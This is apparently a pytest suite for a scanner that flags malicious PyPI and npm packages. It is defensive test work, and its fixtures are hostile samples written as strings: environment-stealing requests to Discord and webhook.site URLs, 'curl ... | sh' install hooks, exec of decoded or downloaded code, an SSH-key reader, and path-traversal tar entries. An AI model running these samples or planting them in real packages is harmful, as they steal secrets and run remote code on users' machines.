"""The samples below imitate real malware patterns. They are only ever read as text."""
import io
import tarfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from app import checks, popular, registry
from app.registry import PackageInfo, Release

NOW = datetime(2026, 12, 1, tzinfo=timezone.utc)


def info(ecosystem="pypi", name="sample", **kw) -> PackageInfo:
    base = dict(ecosystem=ecosystem, name=name, version="1.0.0", summary="", repo_url=None,
                archive_url="", archive_name="")
    return PackageInfo(**{**base, **kw})


def rules(findings, minimum="low"):
    floor = checks.SEVERITIES.index(minimum)
    return {f.rule for f in findings if checks.SEVERITIES.index(f.severity) >= floor}


def severity_of(findings, rule):
    return next(f.severity for f in findings if f.rule == rule)


# --- Python code ---

def test_decoded_exec_is_critical():
    src = "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n"
    found = checks.check_python_file("pkg/a.py", src, False, False)
    assert severity_of(found, "py-exec-decoded") == "critical"


def test_exec_of_downloaded_code_is_critical():
    src = "from urllib.request import urlopen\nexec(urlopen('http://example.com/x').read())\n"
    assert "py-exec-decoded" in rules(checks.check_python_file("a.py", src, False, False), "critical")


def test_env_stealer_is_high():
    src = (
        "import os, json, requests\n"
        "requests.post('https://discord.com/api/webhooks/1/abc', data=json.dumps(dict(os.environ)))\n"
    )
    found = checks.check_python_file("pkg/a.py", src, False, False)
    assert {"py-env-dump", "suspicious-url", "secrets-plus-network"} <= rules(found, "medium")
    assert checks.verdict(checks.score(found)) == "dangerous"


def test_ssh_key_reader_with_network_is_high():
    src = "import socket\nkey = open('/home/u/.ssh/id_rsa').read()\ns = socket.socket()\n"
    assert "secrets-plus-network" in rules(checks.check_python_file("a.py", src, False, False), "high")


def test_setup_py_running_commands_is_high():
    src = "import os\nfrom setuptools import setup\nos.system('curl http://x | sh')\nsetup()\n"
    assert "install-time-code" in rules(checks.check_python_file("setup.py", src, True, False), "high")


def test_plain_setup_py_is_clean():
    src = "from setuptools import setup\nsetup(name='x', version='1.0')\n"
    assert rules(checks.check_python_file("setup.py", src, True, False)) == set()


def test_aliased_imports_are_followed():
    src = "import subprocess as sp\nfrom os import system as run\nsp.Popen(['ls'])\nrun('ls')\n"
    assert "py-process" in rules(checks.check_python_file("a.py", src, False, False))


def test_ordinary_library_code_is_not_flagged():
    src = (
        "import os, subprocess, requests\n"
        "# reads ~/.ssh/id_rsa is only mentioned in this comment\n"
        "token = os.environ.get('API_TOKEN')\n"
        "home = os.environ['HOME']\n"
        "env = os.environ.copy()\n"
        "subprocess.run(['git', 'status'], env=env)\n"
        "r = requests.get('https://api.example.com/v1', headers={'Authorization': token})\n"
        "eval('1 + 1')\n"
    )
    found = checks.check_python_file("pkg/client.py", src, False, False)
    assert rules(found, "medium") == set()
    assert checks.verdict(checks.score(found)) == "clean"


def test_findings_in_tests_folder_do_not_score():
    src = "import base64\nexec(base64.b64decode('eA=='))\n"
    found = checks.check_python_file("tests/test_x.py", src, False, True)
    assert checks.score(found) == 0


def test_unparseable_python_does_not_crash():
    assert isinstance(checks.check_python_file("a.py", "def (:\n", False, False), list)


def test_encoded_blob_and_raw_ip():
    src = f"DATA = '{'QUJD' * 300}'\nURL = 'http://45.61.130.7/payload'\nLOCAL = 'http://127.0.0.1:8000'\n"
    found = checks.check_python_file("a.py", src, False, False)
    assert {"encoded-blob", "suspicious-url"} <= rules(found, "medium")
    assert sum(f.rule == "suspicious-url" for f in found) == 1


# --- JavaScript code ---

def test_js_obfuscated_and_decoded_eval():
    names = " ".join(f"var _0x{i:04x}=1;" for i in range(30))
    src = names + "\neval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());\n"
    found = checks.check_js_file("index.js", src, False, False)
    assert severity_of(found, "js-exec-decoded") == "critical"
    assert severity_of(found, "js-obfuscated") == "high"


def test_js_env_stealer():
    src = (
        "const https = require('https');\n"
        "const data = JSON.stringify(process.env);\n"
        "https.request('https://webhook.site/abc', {method: 'POST'}).end(data);\n"
    )
    assert "secrets-plus-network" in rules(checks.check_js_file("i.js", src, False, False), "high")


def test_js_spreading_env_for_child_process_is_fine():
    src = "const cp = require('child_process');\ncp.spawn('node', [], {env: {...process.env, A: '1'}});\n"
    assert rules(checks.check_js_file("i.js", src, False, False), "medium") == set()


# --- whole packages on disk ---

def write(root: Path, files: dict[str, str]) -> Path:
    for rel, text in files.items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
    return root


def test_npm_install_script_with_download(tmp_path):
    root = write(tmp_path, {"index.js": "module.exports = 1;\n"})
    pkg = info("npm", install_scripts={"preinstall": "curl http://1.2.3.4/x.sh | sh"})
    found, _ = checks.check_files(root, pkg)
    assert severity_of(found, "npm-install-script") == "high"


def test_npm_install_script_file_is_install_time(tmp_path):
    root = write(tmp_path, {"setup.js": "require('child_process').execSync('whoami');\n"})
    pkg = info("npm", install_scripts={"postinstall": "node ./setup.js"})
    found, _ = checks.check_files(root, pkg)
    assert "install-time-code" in rules(found, "high")
    assert severity_of(found, "npm-install-script") == "info"  # not counted twice


def test_pth_file_with_hidden_code(tmp_path):
    root = write(tmp_path, {"evil.pth": "import os; exec(open('/tmp/x').read())\n", "ok.pth": "src\n"})
    found, _ = checks.check_files(root, info())
    assert [f.severity for f in found if f.rule == "pth-code"] == ["high"]


def test_only_limits_scan_and_label_is_added(tmp_path):
    bad = "import os\nos.system('id')\n"
    root = write(tmp_path, {"setup.py": bad, "pkg/other.py": bad})
    found, _ = checks.check_files(root, info(), {"setup.py"}, "(source archive)")
    assert {f.file for f in found} == {"setup.py (source archive)"}


def test_source_match(tmp_path):
    root = write(tmp_path, {"pkg/a.py": "x = 1\n", "pkg/extra.py": "y = 2\n", "pkg/_version.py": ""})
    pkg = info(repo_url="https://github.com/o/r")
    repo = {"src/pkg/a.py", "README.md"}
    assert rules(checks.check_source_match(root, pkg, repo, set())) == {"unpublished-source"}
    assert rules(checks.check_source_match(root, pkg, repo, {"pkg/extra.py"}), "high") == {
        "unpublished-source-flagged"
    }
    assert rules(checks.check_source_match(root, pkg, repo | {"pkg/extra.py"}, set())) == set()
    assert rules(checks.check_source_match(root, pkg, None, set()), "info") == {"source-unavailable"}


# --- name, history, advisories ---

@pytest.mark.parametrize("name,target", [("reqeusts", "requests"), ("python_dateutil", "python-dateutil"),
                                          ("djangoo", "django"), ("numpi", "numpy")])
def test_lookalike_names(name, target):
    assert popular.lookalike_of("pypi", name) == target


@pytest.mark.parametrize("name", ["requests", "authease", "agent-mandates", "flask-login", "six"])
def test_real_names_are_not_lookalikes(name):
    assert popular.lookalike_of("pypi", name) is None


def test_npm_lookalike():
    assert popular.lookalike_of("npm", "expresss") == "express"
    assert popular.lookalike_of("npm", "@scope/lodash") is None


def test_history_flags():
    def rel(version, days_ago, size=100_000, publisher=None):
        return Release(version, NOW - timedelta(days=days_ago), size, publisher)

    new = info(releases=[rel("0.1", 5)])
    assert {"new-package", "no-repository"} <= rules(checks.check_history(new, NOW))

    dormant = info(repo_url="https://github.com/o/r", releases=[rel("1.0", 1500), rel("1.1", 3)])
    assert rules(checks.check_history(dormant, NOW)) == {"dormant-then-updated"}

    hijack = info("npm", repo_url="https://github.com/o/r", releases=[
        rel("1.0", 400, publisher="alice"), rel("1.1", 300, publisher="alice"),
        rel("1.2", 2, size=900_000, publisher="mallory")])
    assert rules(checks.check_history(hijack, NOW)) == {"new-publisher", "size-jump"}

    steady = info(repo_url="https://github.com/o/r", releases=[rel("1.0", 400), rel("1.1", 200), rel("1.2", 40)])
    assert rules(checks.check_history(steady, NOW)) == set()


def test_vulnerabilities():
    found = checks.check_vulnerabilities([{"id": "MAL-2026-1", "summary": "Malicious code"},
                                          {"id": "GHSA-xxxx", "summary": "Bug"}])
    assert [f.severity for f in found] == ["critical", "medium"]
    assert checks.check_vulnerabilities([]) == []
    assert checks.check_vulnerabilities(None)[0].severity == "info"


def test_score_and_verdict():
    f = lambda sev, rule="r": checks.Finding(rule, sev, "", "")
    assert checks.score([]) == 0
    assert checks.score([f("low")] * 50) < 15  # repeats of one weak signal stay clean
    assert checks.verdict(checks.score([f("critical"), f("high", "b")])) == "dangerous"
    assert checks.score([f("critical", str(i)) for i in range(5)]) == 100


# --- manifests ---

def test_requirements_parsing():
    text = "requests==2.31.0\nDjango>=4.0  # web\nuvicorn[standard]\n-r other.txt\ngit+https://x/y.git\n\nrequests\n"
    assert checks.load_manifest_names("requirements.txt", text) == [
        {"ecosystem": "pypi", "name": "requests", "version": None},
        {"ecosystem": "pypi", "name": "Django", "version": None},
        {"ecosystem": "pypi", "name": "uvicorn", "version": None},
    ]


def test_package_json_parsing():
    text = '{"dependencies": {"express": "^4.18.2", "left-pad": "*"}, "devDependencies": {"vite": "5.0.0"}}'
    assert checks.load_manifest_names("package.json", text) == [
        {"ecosystem": "npm", "name": "express", "version": "4.18.2"},
        {"ecosystem": "npm", "name": "left-pad", "version": None},
        {"ecosystem": "npm", "name": "vite", "version": "5.0.0"},
    ]


# --- unpacking ---

def test_unpack_refuses_to_escape_and_skips_links(tmp_path):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, data in [("pkg-1.0/ok.py", b"x = 1\n"), ("../escape.py", b"bad\n"), ("/abs.py", b"bad\n")]:
            member = tarfile.TarInfo(name)
            member.size = len(data)
            tf.addfile(member, io.BytesIO(data))
        link = tarfile.TarInfo("pkg-1.0/link")
        link.type = tarfile.SYMTYPE
        link.linkname = "/etc/passwd"
        tf.addfile(link)
    dest = tmp_path / "out"
    root = registry.unpack(buf.getvalue(), "pkg-1.0.tar.gz", dest)
    assert root == dest / "pkg-1.0"
    assert sorted(p.name for p in dest.rglob("*") if p.is_file()) == ["ok.py"]
    assert not (tmp_path / "escape.py").exists()


def test_setup_py_maintainer_shortcuts_are_not_install_time():
    src = (
        "import os, sys\nfrom setuptools import setup\n"
        "if sys.argv[-1] == 'publish':\n    os.system('twine upload dist/*')\n    sys.exit()\n"
        "about = {}\nexec(open('pkg/__version__.py').read(), about)\nsetup(name='x')\n"
    )
    assert "install-time-code" not in rules(checks.check_python_file("setup.py", src, True, False))


def test_setup_py_else_branch_still_counts():
    src = "import os, sys\nif sys.argv[-1] == 'x':\n    pass\nelse:\n    os.system('id')\n"
    assert "install-time-code" in rules(checks.check_python_file("setup.py", src, True, False))


def test_repo_file_list_reads_the_source_archive(monkeypatch):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name in ("repo-abc123/src/pkg/a.py", "repo-abc123/README.md"):
            member = tarfile.TarInfo(name)
            tf.addfile(member, io.BytesIO(b""))
    monkeypatch.setattr(registry, "download", lambda url: buf.getvalue())
    assert registry.repo_file_list("https://github.com/o/repo") == {"src/pkg/a.py", "README.md"}
    assert registry.repo_file_list("https://gitlab.com/o/repo") is None
